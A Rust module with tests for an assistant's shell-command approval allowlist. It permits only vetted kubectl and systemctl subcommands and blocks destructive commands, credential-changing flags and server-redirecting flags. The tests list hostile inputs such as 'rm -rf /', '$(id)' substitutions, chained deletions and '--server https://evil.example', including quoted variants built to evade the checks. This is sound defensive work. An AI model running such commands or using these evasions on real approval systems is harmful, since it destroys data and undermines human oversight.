// Copyright (c) 2025 Shaun Arman
// MIT License - see LICENSE file for details

//! User-approved commands: rules a person adds (from the approval dialog or
//! Settings) so a command that would normally ask for approval runs without
//! asking. Only a person can create or remove rules; the assistant has no tool
//! for it. Tier 3 (destructive) commands can never be allowed, and a command
//! that is only partly covered still asks.
//!
//! Two kinds of rule exist. An *exact* rule is one precise command line (bound to
//! the kubeconfig and working directory it was approved in). A *command* rule covers
//! a command and subcommand with any arguments, but only for the small vetted set
//! below; everything else can only be allowed as an exact line.

use crate::shell::classifier::{
    ClassificationResult, CommandClassifier, CommandComponent, CommandTier,
};
use serde::{Deserialize, Serialize};

const MAX_PATTERN_LEN: usize = 2000;

/// The only commands that may be allowed as a command rule, with the subcommands that
/// do a bounded job. Anything that can carry its own payload or run a program
/// (`kubectl apply|create|patch|edit|exec|config`, `systemctl enable|link|edit`,
/// shells, interpreters, `ansible-playbook`, `helm`, ...) is deliberately absent and
/// can only be allowed as an exact command line.
const VETTED_COMMAND_RULES: &[(&str, &[&str])] = &[
    ("kubectl", &["rollout", "scale", "cordon", "uncordon"]),
    (
        "systemctl",
        &["restart", "reload", "try-restart", "reload-or-restart"],
    ),
];

/// Flags no command rule covers: they widen what a command touches (every object, a
/// selector, a remote manifest), skip safety checks, or write files.
const UNSAFE_FLAGS: &[&str] = &[
    "-f",
    "--filename",
    "-k",
    "--kustomize",
    "-R",
    "--recursive",
    "--all",
    "-A",
    "--all-namespaces",
    "-l",
    "--selector",
    "--field-selector",
    "--raw",
    "--force",
    "--grace-period",
    "--now",
    "--profile",
    "--profile-output",
    "--cache-dir",
    "--job-mode",
    "--no-block",
];

/// systemd units whose restart can cut the machine off or take it down.
const CRITICAL_UNIT_PREFIXES: &[&str] = &[
    "ssh",
    "systemd-",
    "dbus",
    "networking",
    "network",
    "netplan",
    "wpa_supplicant",
    "getty",
    "serial-getty",
    "user@",
    "user-",
    "init",
    "rescue",
    "emergency",
    "poweroff",
    "reboot",
    "halt",
    "kexec",
    "shutdown",
    "sysinit",
    "multi-user",
    "basic",
    "default",
    "k3s",
    "kubelet",
    "containerd",
    "docker",
    "pve",
    "corosync",
    "ceph",
];

/// Flags that change which server, credentials, identity or machine a command acts on.
/// A command rule never covers a command that carries one.
const KUBECTL_TARGET_FLAGS: &[&str] = &[
    "--server",
    "-s",
    "--kubeconfig",
    "--token",
    "--as",
    "--as-group",
    "--as-uid",
    "--certificate-authority",
    "--client-certificate",
    "--client-key",
    "--insecure-skip-tls-verify",
    "--username",
    "--password",
    "--cluster",
    "--user",
    "--context",
    "--tls-server-name",
    "--proxy-url",
    "--disable-compression",
];
const SYSTEMCTL_TARGET_FLAGS: &[&str] = &["-H", "--host", "-M", "--machine", "--root", "--image"];

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum RuleKind {
    /// This precise command line.
    Exact,
    /// A vetted command and subcommand (`kubectl rollout`) with any arguments.
    Command,
}

impl RuleKind {
    pub fn as_str(self) -> &'static str {
        match self {
            RuleKind::Exact => "exact",
            RuleKind::Command => "command",
        }
    }

    pub fn parse(text: &str) -> Result<Self, String> {
        match text {
            "exact" => Ok(RuleKind::Exact),
            "command" => Ok(RuleKind::Command),
            other => Err(format!(
                "Unknown rule kind '{other}' (use exact or command)"
            )),
        }
    }
}

/// Where a command is being run: the kubeconfig and working directory the assistant
/// chose. A rule approved in one place does not apply in another.
#[derive(Debug, Clone, Default)]
pub struct RunContext {
    pub kubeconfig_id: Option<String>,
    pub working_dir: Option<String>,
    pub mentions_kubectl: bool,
}

impl RunContext {
    /// The context string a new rule of `kind` is bound to.
    pub fn context_for(&self, kind: RuleKind) -> String {
        match kind {
            RuleKind::Exact => format!(
                "kc={};cwd={}",
                self.kubeconfig_id.as_deref().unwrap_or("-"),
                self.working_dir.as_deref().unwrap_or("-")
            ),
            RuleKind::Command if self.mentions_kubectl => {
                format!("kc={}", self.kubeconfig_id.as_deref().unwrap_or("-"))
            }
            RuleKind::Command => ANY_CONTEXT.to_string(),
        }
    }
}

/// A rule bound to no particular place (added from Settings, or a non-kubectl command rule).
pub const ANY_CONTEXT: &str = "*";

/// A rule as shown in Settings and held in memory or the database.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct AllowEntry {
    pub id: String,
    pub kind: RuleKind,
    pub pattern: String,
    pub persistent: bool,
    /// `*` for any place, otherwise the kubeconfig / working directory it was approved in.
    pub context: String,
    pub created_at: String,
    pub last_used_at: Option<String>,
    pub use_count: i64,
}

fn is_invisible(c: char) -> bool {
    c.is_control()
        || matches!(
            c,
            '\u{200B}'..='\u{200F}'
                | '\u{202A}'..='\u{202E}'
                | '\u{2060}'..='\u{2064}'
                | '\u{2066}'..='\u{2069}'
                | '\u{FEFF}'
        )
}

/// Checks a rule before it is stored. Returns the normalised pattern.
pub fn validate_rule(kind: RuleKind, pattern: &str) -> Result<String, String> {
    let pattern = pattern.trim();
    if pattern.is_empty() {
        return Err("The command cannot be empty".to_string());
    }
    if pattern.len() > MAX_PATTERN_LEN {
        return Err(format!(
            "The command is longer than {MAX_PATTERN_LEN} characters"
        ));
    }
    if pattern.chars().any(is_invisible) {
        return Err(
            "The command cannot contain control, line-break or invisible characters".to_string(),
        );
    }

    let classification = CommandClassifier::new().classify(pattern);
    if classification.tier == CommandTier::Tier3 {
        return Err("Destructive (Tier 3) commands can never be allowed".to_string());
    }
    if classification.tier == CommandTier::Tier1 {
        return Err("That command already runs without approval".to_string());
    }

    match kind {
        RuleKind::Exact => {
            if !classification.risk_factors.is_empty() || pattern.contains(['$', '`', '{', '*']) {
                return Err(
                    "An exact rule cannot contain variables, substitutions, globs, brace expansion or redirection: what runs could change"
                        .to_string(),
                );
            }
            if crate::shell::executor::redact_command(pattern) != pattern
                || has_url_credentials(pattern)
            {
                return Err(
                    "The command appears to contain a secret value, which would be stored in plain text"
                        .to_string(),
                );
            }
            Ok(pattern.to_string())
        }
        RuleKind::Command => {
            let words: Vec<&str> = pattern.split_whitespace().collect();
            if words.is_empty() || words.len() > 2 || !words.iter().all(|w| is_plain_word(w)) {
                return Err(
                    "Use a command and subcommand with plain characters only (for example: kubectl rollout)"
                        .to_string(),
                );
            }
            let Some((_, subs)) = VETTED_COMMAND_RULES.iter().find(|(c, _)| *c == words[0]) else {
                return Err(not_vetted(words[0]));
            };
            let Some(sub) = words.get(1) else {
                return Err(format!(
                    "'{}' needs a subcommand in a rule (for example: {} {})",
                    words[0], words[0], subs[0]
                ));
            };
            if !subs.contains(sub) {
                return Err(not_vetted(&format!("{} {sub}", words[0])));
            }
            Ok(words.join(" "))
        }
    }
}

fn not_vetted(what: &str) -> String {
    format!(
        "'{what}' can only be allowed as an exact command line: it can run programs or carry its own payload. Command rules cover only a short vetted list (kubectl rollout, scale, cordon, uncordon; systemctl restart, reload)"
    )
}

fn has_url_credentials(text: &str) -> bool {
    text.split_whitespace().any(|w| {
        w.split_once("://")
            .is_some_and(|(_, rest)| rest.split('/').next().is_some_and(|h| h.contains('@')))
    })
}

fn is_plain_word(word: &str) -> bool {
    let mut chars = word.chars();
    chars.next().is_some_and(|c| c.is_ascii_lowercase())
        && chars.all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || matches!(c, '-' | '_'))
}

/// True if the component's text is plain enough that what we vetted is what runs: no
/// quoting, escaping or expansion (variables, braces, globs, `~`, cmd `^ % !`) that a shell
/// would resolve differently, and no combined short flags (`-Rs url`).
fn component_is_plain(component: &CommandComponent) -> bool {
    let bad = |w: &str| {
        w.contains([
            '"', '\'', '\\', '$', '`', '{', '}', '*', '?', '[', ']', '~', '^', '%', '!', '(', ')',
        ])
    };
    let combined_short = |a: &str| a.starts_with('-') && !a.starts_with("--") && a.len() > 2;
    !bad(&component.command)
        && component.subcommand.as_deref().is_none_or(|s| !bad(s))
        && !component.args.iter().any(|a| bad(a) || combined_short(a))
}

/// True if a component names a different server, credential, identity or machine, uses a
/// flag command rules never cover, or (systemctl) targets a unit that is unsafe to restart.
fn changes_target(component: &CommandComponent) -> bool {
    let flags: &[&str] = match component.command.as_str() {
        "kubectl" => KUBECTL_TARGET_FLAGS,
        "systemctl" => SYSTEMCTL_TARGET_FLAGS,
        _ => return false,
    };
    let flagged = component.args.iter().any(|arg| {
        let flag = arg.split('=').next().unwrap_or(arg);
        flags.contains(&flag)
            || UNSAFE_FLAGS.contains(&flag)
            // Glued short forms: `-sURL`, `-Hhost`.
            || (!arg.starts_with("--")
                && flags.iter().any(|f| {
                    f.len() == 2 && !f.starts_with("--") && arg.starts_with(f) && arg.len() > 2
                }))
    });
    if flagged {
        return true;
    }
    component.command == "systemctl"
        && component
            .args
            .iter()
            .filter(|a| !a.starts_with('-'))
            .any(|unit| {
                let u = unit.to_lowercase();
                u.contains('/')
                    || u.ends_with(".target")
                    || u.ends_with(".mount")
                    || u.ends_with(".socket")
                    || CRITICAL_UNIT_PREFIXES.iter().any(|p| u.starts_with(p))
            })
}

/// The command rule that would cover one component, such as `kubectl rollout`.
fn component_rule(component: &CommandComponent) -> String {
    match component.subcommand.as_deref() {
        Some(sub) => format!("{} {sub}", component.command),
        None => component.command.clone(),
    }
}

/// The command rules to offer for an approval: one per operation that needs approval.
/// Empty when none can be offered (other risk factors apply, or a rule would be refused).
pub fn offered_command_rules(classification: &ClassificationResult) -> Vec<String> {
    if classification.tier != CommandTier::Tier2
        || !classification.risk_factors.is_empty()
        || classification.escalating.is_empty()
    {
        return Vec::new();
    }
    let mut rules: Vec<String> = Vec::new();
    for component in &classification.escalating {
        if !component_is_plain(component) || changes_target(component) {
            return Vec::new();
        }
        let Ok(rule) = validate_rule(RuleKind::Command, &component_rule(component)) else {
            return Vec::new();
        };
        if !rules.contains(&rule) {
            rules.push(rule);
        }
    }
    rules
}

fn rule_matches(entry: &AllowEntry, component: &CommandComponent) -> bool {
    let mut words = entry.pattern.split_whitespace();
    let (Some(command), Some(sub)) = (words.next(), words.next()) else {
        return false;
    };
    component.command == command && component.subcommand.as_deref() == Some(sub)
}

fn context_applies(entry: &AllowEntry, ctx: &RunContext) -> bool {
    entry.context == ANY_CONTEXT || entry.context == ctx.context_for(entry.kind)
}

/// Ids of the rules that let `command` run without asking, or `None` when it must
/// still ask (or is denied). Every part that needs approval has to be covered.
pub fn covering_rules(
    entries: &[AllowEntry],
    command: &str,
    classification: &ClassificationResult,
    ctx: &RunContext,
) -> Option<Vec<String>> {
    if classification.tier != CommandTier::Tier2 {
        return None;
    }
    let command = command.trim();
    if let Some(exact) = entries
        .iter()
        .find(|e| e.kind == RuleKind::Exact && e.pattern == command && context_applies(e, ctx))
    {
        return Some(vec![exact.id.clone()]);
    }
    if !classification.risk_factors.is_empty() || classification.escalating.is_empty() {
        return None;
    }
    let mut ids: Vec<String> = Vec::new();
    for component in &classification.escalating {
        if !component_is_plain(component) || changes_target(component) {
            return None;
        }
        let entry = entries.iter().find(|e| {
            e.kind == RuleKind::Command && rule_matches(e, component) && context_applies(e, ctx)
        })?;
        if !ids.contains(&entry.id) {
            ids.push(entry.id.clone());
        }
    }
    Some(ids)
}

// ── Storage ──────────────────────────────────────────────────────────────────

/// Saved rules, oldest first. Rows that fail validation (for example a command the
/// classifier now treats as destructive) are skipped rather than trusted.
pub fn load_persistent(conn: &rusqlite::Connection) -> Vec<AllowEntry> {
    let Ok(mut stmt) = conn.prepare(
        "SELECT id, kind, pattern, context, created_at, last_used_at, use_count
         FROM shell_allowlist ORDER BY created_at, id",
    ) else {
        return Vec::new();
    };
    let rows = stmt.query_map([], |row| {
        Ok((
            row.get::<_, String>(0)?,
            row.get::<_, String>(1)?,
            row.get::<_, String>(2)?,
            row.get::<_, String>(3)?,
            row.get::<_, String>(4)?,
            row.get::<_, Option<String>>(5)?,
            row.get::<_, i64>(6)?,
        ))
    });
    let Ok(rows) = rows else {
        return Vec::new();
    };
    rows.filter_map(Result::ok)
        .filter_map(
            |(id, kind, pattern, context, created_at, last_used_at, use_count)| {
                let kind = RuleKind::parse(&kind).ok()?;
                if validate_rule(kind, &pattern).is_err() {
                    tracing::warn!(rule = %id, "Ignoring a saved approved-command rule that no longer validates");
                    return None;
                }
                Some(AllowEntry {
                    id,
                    kind,
                    pattern,
                    persistent: true,
                    context,
                    created_at,
                    last_used_at,
                    use_count,
                })
            },
        )
        .collect()
}

/// Saves a rule, or returns the existing one with the same kind, pattern and context.
pub fn insert_persistent(
    conn: &rusqlite::Connection,
    kind: RuleKind,
    pattern: &str,
    context: &str,
) -> Result<AllowEntry, String> {
    let pattern = validate_rule(kind, pattern)?;
    conn.execute(
        "INSERT OR IGNORE INTO shell_allowlist (id, kind, pattern, context) VALUES (?1, ?2, ?3, ?4)",
        rusqlite::params![
            uuid::Uuid::now_v7().to_string(),
            kind.as_str(),
            pattern,
            context
        ],
    )
    .map_err(|e| format!("Failed to save the rule: {e}"))?;
    load_persistent(conn)
        .into_iter()
        .find(|e| e.kind == kind && e.pattern == pattern && e.context == context)
        .ok_or_else(|| "The rule was not saved".to_string())
}

pub fn delete_persistent(conn: &rusqlite::Connection, id: &str) -> Result<bool, String> {
    conn.execute("DELETE FROM shell_allowlist WHERE id = ?1", [id])
        .map(|n| n > 0)
        .map_err(|e| format!("Failed to remove the rule: {e}"))
}

pub fn record_use(conn: &rusqlite::Connection, ids: &[String]) {
    for id in ids {
        let _ = conn.execute(
            "UPDATE shell_allowlist
             SET use_count = use_count + 1, last_used_at = datetime('now') WHERE id = ?1",
            [id],
        );
    }
}

/// A new in-memory rule that lasts until the app closes.
pub fn new_session_entry(
    kind: RuleKind,
    pattern: &str,
    context: &str,
) -> Result<AllowEntry, String> {
    let pattern = validate_rule(kind, pattern)?;
    Ok(AllowEntry {
        id: format!("session-{}", uuid::Uuid::now_v7()),
        kind,
        pattern,
        persistent: false,
        context: context.to_string(),
        created_at: chrono::Utc::now().to_rfc3339(),
        last_used_at: None,
        use_count: 0,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn entry(id: &str, kind: RuleKind, pattern: &str) -> AllowEntry {
        AllowEntry {
            id: id.to_string(),
            kind,
            pattern: pattern.to_string(),
            persistent: true,
            context: ANY_CONTEXT.to_string(),
            created_at: "2026-12-25T00:00:00Z".to_string(),
            last_used_at: None,
            use_count: 0,
        }
    }

    fn classify(command: &str) -> ClassificationResult {
        CommandClassifier::new().classify(command)
    }

    fn covered(entries: &[AllowEntry], cmd: &str) -> Option<Vec<String>> {
        covering_rules(entries, cmd, &classify(cmd), &RunContext::default())
    }

    fn db() -> rusqlite::Connection {
        let conn = rusqlite::Connection::open_in_memory().unwrap();
        crate::db::migrations::run_migrations(&conn).unwrap();
        conn
    }

    #[test]
    fn destructive_commands_can_never_be_allowed() {
        for (kind, pattern) in [
            (RuleKind::Exact, "rm -rf /tmp/x"),
            (RuleKind::Command, "rm"),
            (RuleKind::Command, "RM"),
            (RuleKind::Exact, "RM -rf /tmp/x"),
            (RuleKind::Exact, "Del /s /q C:\\x"),
            (RuleKind::Exact, "Remove-Item -Recurse x"),
            (RuleKind::Exact, "shutdown.exe /s"),
            (RuleKind::Exact, "kubectl get pods; rm -rf x"),
            (RuleKind::Exact, "echo hi | shutdown now"),
        ] {
            let err = validate_rule(kind, pattern).unwrap_err();
            assert!(err.contains("Tier 3"), "{pattern}: {err}");
        }
    }

    #[test]
    fn commands_that_already_run_freely_are_not_stored() {
        let err = validate_rule(RuleKind::Exact, "kubectl get pods -A").unwrap_err();
        assert!(err.contains("already runs"), "{err}");
    }

    #[test]
    fn only_a_short_vetted_list_can_be_a_command_rule() {
        for ok in [
            "kubectl rollout",
            "kubectl scale",
            "kubectl cordon",
            "systemctl restart",
        ] {
            assert_eq!(validate_rule(RuleKind::Command, ok).unwrap(), ok);
        }
        for bad in [
            "bash",
            "sh",
            "osascript",
            "ansible-playbook",
            "helm",
            "docker",
            "tar",
            "make",
            "python3.11",
            "Kubectl rollout",
            "kubectl",
            "kubectl exec",
            "kubectl apply",
            "kubectl create",
            "kubectl config",
            "kubectl foo",
            "systemctl enable",
            "systemctl link",
            "systemctl edit",
            "kubectl.exe rollout",
            "kubectl rollout restart",
            "kubectl 'rollout'",
            "kubectl delete",
            "kubectl set",
            "kubectl label",
            "kubectl taint",
            "kubectl drain",
            "qm stop",
            "systemctl start",
            "systemctl stop",
        ] {
            assert!(validate_rule(RuleKind::Command, bad).is_err(), "{bad}");
        }
    }

    #[test]
    fn exact_rules_can_hold_any_non_destructive_line() {
        assert!(validate_rule(RuleKind::Exact, "kubectl exec -n prod pod/a -- ls /").is_ok());
        assert!(validate_rule(RuleKind::Exact, "bash ./deploy.sh").is_ok());
    }

    #[test]
    fn exact_rules_refuse_secrets_invisible_and_oversized_text() {
        for bad in [
            "systemctl restart x --token=abc123",
            "curl https://user@host.example/x -X POST",
            "curl -X POST https://user:pw@host.example/x",
            "kubectl delete pod a\u{202E}b",
            "kubectl delete pod $(id)",
            "kubectl delete pod x > /tmp/o",
            "kubectl delete pod web-*",
            "kubectl delete pod a\u{200B}b",
            "kubectl delete pod a\nkubectl delete pod b",
            "",
            "   ",
        ] {
            assert!(validate_rule(RuleKind::Exact, bad).is_err(), "{bad:?}");
        }
        let long = format!("kubectl delete pod {}", "a".repeat(MAX_PATTERN_LEN));
        assert!(validate_rule(RuleKind::Exact, &long).is_err());
    }

    #[test]
    fn an_exact_rule_covers_only_that_line() {
        let entries = vec![entry("1", RuleKind::Exact, "kubectl delete pod web-1")];
        assert_eq!(
            covered(&entries, "kubectl delete pod web-1"),
            Some(vec!["1".to_string()])
        );
        assert_eq!(
            covered(&entries, "  kubectl delete pod web-1  "),
            Some(vec!["1".to_string()])
        );
        assert_eq!(covered(&entries, "kubectl delete pod web-2"), None);
        assert_eq!(covered(&entries, "kubectl delete pod web-1 -A"), None);
    }

    #[test]
    fn an_exact_rule_is_bound_to_the_kubeconfig_and_directory() {
        let ctx_a = RunContext {
            kubeconfig_id: Some("dev".into()),
            working_dir: Some("/srv/a".into()),
            mentions_kubectl: true,
        };
        let mut e = entry("1", RuleKind::Exact, "kubectl delete pod web-1");
        e.context = ctx_a.context_for(RuleKind::Exact);
        let cmd = "kubectl delete pod web-1";
        let c = classify(cmd);
        assert!(covering_rules(&[e.clone()], cmd, &c, &ctx_a).is_some());
        let other_cluster = RunContext {
            kubeconfig_id: Some("prod".into()),
            ..ctx_a.clone()
        };
        assert!(covering_rules(&[e.clone()], cmd, &c, &other_cluster).is_none());
        let other_dir = RunContext {
            working_dir: Some("/srv/b".into()),
            ..ctx_a
        };
        assert!(covering_rules(&[e], cmd, &c, &other_dir).is_none());
    }

    #[test]
    fn a_kubectl_command_rule_is_bound_to_the_kubeconfig() {
        let ctx = RunContext {
            kubeconfig_id: Some("dev".into()),
            working_dir: None,
            mentions_kubectl: true,
        };
        let mut e = entry("1", RuleKind::Command, "kubectl rollout");
        e.context = ctx.context_for(RuleKind::Command);
        let cmd = "kubectl rollout restart deploy/a";
        let c = classify(cmd);
        assert!(covering_rules(&[e.clone()], cmd, &c, &ctx).is_some());
        let prod = RunContext {
            kubeconfig_id: Some("prod".into()),
            ..ctx
        };
        assert!(covering_rules(&[e], cmd, &c, &prod).is_none());
    }

    #[test]
    fn a_command_rule_covers_its_subcommand_with_any_arguments() {
        let entries = vec![entry("1", RuleKind::Command, "kubectl rollout")];
        for cmd in [
            "kubectl rollout restart deploy/a",
            "kubectl rollout restart deploy/a -n prod",
            "kubectl rollout undo deploy/a --to-revision=2",
        ] {
            assert_eq!(covered(&entries, cmd), Some(vec!["1".to_string()]), "{cmd}");
        }
        for cmd in [
            "kubectl delete pod a",
            "kubectl scale deploy/a --replicas=0",
        ] {
            assert_eq!(covered(&entries, cmd), None, "{cmd}");
        }
    }

    #[test]
    fn every_part_that_needs_approval_must_be_covered() {
        let entries = vec![entry("1", RuleKind::Command, "kubectl rollout")];
        let both = "kubectl rollout restart deploy/a && kubectl scale deploy/b --replicas=2";
        assert_eq!(covered(&entries, both), None);
        let mut two = entries.clone();
        two.push(entry("2", RuleKind::Command, "kubectl scale"));
        let ids = covered(&two, both).unwrap();
        assert_eq!(ids.len(), 2);
    }

    #[test]
    fn a_command_hidden_in_a_nested_shell_needs_its_own_rule() {
        let entries = vec![entry("1", RuleKind::Command, "kubectl rollout")];
        let cmd = "bash -c 'kubectl rollout restart deploy/a; kubectl delete pod x'";
        assert_eq!(covered(&entries, cmd), None);
    }

    #[test]
    fn a_command_rule_never_covers_a_command_with_other_risk_flags() {
        let entries = vec![entry("1", RuleKind::Command, "kubectl rollout")];
        for cmd in [
            "kubectl rollout restart deploy/a > /etc/x",
            "kubectl rollout restart deploy/a $(id)",
            "kubectl rollout restart deploy/a `id`",
        ] {
            assert_eq!(covered(&entries, cmd), None, "{cmd}");
            assert!(offered_command_rules(&classify(cmd)).is_empty(), "{cmd}");
        }
    }

    #[test]
    fn a_command_rule_never_covers_a_changed_server_or_identity() {
        let entries = vec![entry("1", RuleKind::Command, "kubectl rollout")];
        for cmd in [
            "kubectl rollout restart deploy/a --server https://evil.example",
            "kubectl rollout restart deploy/a --server=https://evil.example",
            "kubectl rollout restart deploy/a -s https://evil.example",
            "kubectl rollout restart deploy/a -shttps://evil.example",
            "kubectl rollout restart deploy/a --token abc",
            "kubectl rollout restart deploy/a --as system:admin",
            "kubectl rollout restart deploy/a --context prod",
            "kubectl rollout restart deploy/a --insecure-skip-tls-verify",
            "kubectl rollout restart deploy/a --kubeconfig=/tmp/k",
        ] {
            assert_eq!(covered(&entries, cmd), None, "{cmd}");
            assert!(offered_command_rules(&classify(cmd)).is_empty(), "{cmd}");
        }
    }

    #[test]
    fn quoted_or_escaped_connection_flags_do_not_slip_past() {
        let entries = vec![entry("1", RuleKind::Command, "kubectl rollout")];
        for cmd in [
            r#"kubectl rollout restart deploy/a "--server=https://evil.example""#,
            "kubectl rollout restart deploy/a '--as=system:admin'",
            r"kubectl rollout restart deploy/a --ser\ver=https://evil",
            r#"kubectl rollout restart deploy/a --kube"config"=/tmp/k"#,
            "kubectl rollout restart deploy/a '-s' https://evil",
            "kubectl rollout restart deploy/a --con''text prod",
        ] {
            assert_eq!(covered(&entries, cmd), None, "{cmd}");
            assert!(offered_command_rules(&classify(cmd)).is_empty(), "{cmd}");
        }
    }

    #[test]
    fn expansion_combined_flags_and_widening_flags_are_never_covered() {
        let entries = vec![
            entry("1", RuleKind::Command, "kubectl rollout"),
            entry("2", RuleKind::Command, "kubectl scale"),
            entry("3", RuleKind::Command, "systemctl restart"),
        ];
        for cmd in [
            "kubectl rollout restart deploy/a {--server=http://evil.example,deploy/b}; kubectl rollout status deploy/a",
            "kubectl rollout restart deploy/a -Rs http://evil.example",
            "systemctl restart nginx -qH root@other",
            "kubectl scale deploy --all --replicas=0 -n prod",
            "kubectl scale deploy -A --replicas=0",
            "kubectl scale -l app=x --replicas=0",
            "kubectl scale -f https://evil.example/x.yaml --replicas=1",
            "kubectl rollout status deploy/a --profile-output=/tmp/x --profile=cpu",
            "systemctl restart sshd",
            "systemctl restart systemd-networkd",
            "systemctl restart reboot.target",
            "systemctl restart *.service",
            "systemctl restart /home",
            "systemctl restart nginx --job-mode=isolate",
        ] {
            assert_eq!(covered(&entries, cmd), None, "{cmd}");
        }
        assert!(covered(&entries, "systemctl restart nginx").is_some());
    }

    #[test]
    fn systemctl_rules_do_not_cover_other_hosts_or_roots() {
        let entries = vec![entry("1", RuleKind::Command, "systemctl restart")];
        assert!(covered(&entries, "systemctl restart nginx").is_some());
        for cmd in [
            "systemctl restart nginx -H root@other",
            "systemctl restart nginx --host=other",
            "systemctl restart nginx --root=/mnt",
            "systemctl restart nginx -M container",
        ] {
            assert_eq!(covered(&entries, cmd), None, "{cmd}");
        }
    }

    #[test]
    fn a_stored_tier3_or_free_rule_never_applies() {
        let entries = vec![
            entry("1", RuleKind::Exact, "rm -rf /tmp/x"),
            entry("2", RuleKind::Exact, "kubectl get pods"),
        ];
        assert_eq!(covered(&entries, "rm -rf /tmp/x"), None);
        assert_eq!(covered(&entries, "kubectl get pods"), None);
    }

    #[test]
    fn offered_rules_list_each_operation_once() {
        let c = classify("kubectl rollout restart deploy/a && kubectl rollout status deploy/a");
        assert_eq!(
            offered_command_rules(&c),
            vec!["kubectl rollout".to_string()]
        );
        let c = classify("kubectl rollout restart deploy/a && kubectl scale deploy/b --replicas=2");
        assert_eq!(
            offered_command_rules(&c),
            vec!["kubectl rollout".to_string(), "kubectl scale".to_string()]
        );
        // Not vetted: only an exact line can be allowed.
        assert!(offered_command_rules(&classify("kubectl apply -f x.yaml")).is_empty());
        assert!(offered_command_rules(&classify("bash ./deploy.sh")).is_empty());
    }

    #[test]
    fn rule_kind_round_trips_through_text() {
        assert_eq!(RuleKind::parse("exact").unwrap(), RuleKind::Exact);
        assert_eq!(RuleKind::parse("command").unwrap(), RuleKind::Command);
        assert!(RuleKind::parse("regex").is_err());
        assert_eq!(RuleKind::Exact.as_str(), "exact");
    }

    #[test]
    fn saved_rules_round_trip_and_deduplicate() {
        let conn = db();
        let a = insert_persistent(&conn, RuleKind::Command, " kubectl  rollout ", "*").unwrap();
        let b = insert_persistent(&conn, RuleKind::Command, "kubectl rollout", "*").unwrap();
        assert_eq!(a.id, b.id);
        assert!(a.persistent);
        assert_eq!(a.pattern, "kubectl rollout");
        let other =
            insert_persistent(&conn, RuleKind::Command, "kubectl rollout", "kc=dev").unwrap();
        assert_ne!(a.id, other.id);
        let e = insert_persistent(&conn, RuleKind::Exact, "systemctl restart nginx", "*").unwrap();
        assert_eq!(load_persistent(&conn).len(), 3);
        assert!(delete_persistent(&conn, &e.id).unwrap());
        assert!(!delete_persistent(&conn, &e.id).unwrap());
        assert_eq!(load_persistent(&conn).len(), 2);
    }

    #[test]
    fn storage_refuses_what_validation_refuses() {
        let conn = db();
        assert!(insert_persistent(&conn, RuleKind::Exact, "rm -rf /", "*").is_err());
        assert!(insert_persistent(&conn, RuleKind::Command, "bash", "*").is_err());
        assert!(load_persistent(&conn).is_empty());
    }

    #[test]
    fn a_stored_row_that_no_longer_validates_is_ignored() {
        let conn = db();
        for (id, kind, pattern) in [
            ("x", "exact", "rm -rf /tmp/a"),
            ("y", "command", "bash"),
            ("z", "command", "RM"),
        ] {
            conn.execute(
                "INSERT INTO shell_allowlist (id, kind, pattern) VALUES (?1, ?2, ?3)",
                [id, kind, pattern],
            )
            .unwrap();
        }
        assert!(load_persistent(&conn).is_empty());
    }

    #[test]
    fn recording_use_updates_the_counter() {
        let conn = db();
        let e = insert_persistent(&conn, RuleKind::Command, "kubectl rollout", "*").unwrap();
        record_use(&conn, &[e.id.clone(), e.id.clone()]);
        let again = load_persistent(&conn).remove(0);
        assert_eq!(again.use_count, 2);
        assert!(again.last_used_at.is_some());
    }

    #[test]
    fn session_rules_are_marked_not_persistent() {
        let e = new_session_entry(RuleKind::Exact, "systemctl restart nginx", "*").unwrap();
        assert!(!e.persistent && e.id.starts_with("session-"));
        assert!(new_session_entry(RuleKind::Exact, "shutdown now", "*").is_err());
    }
}
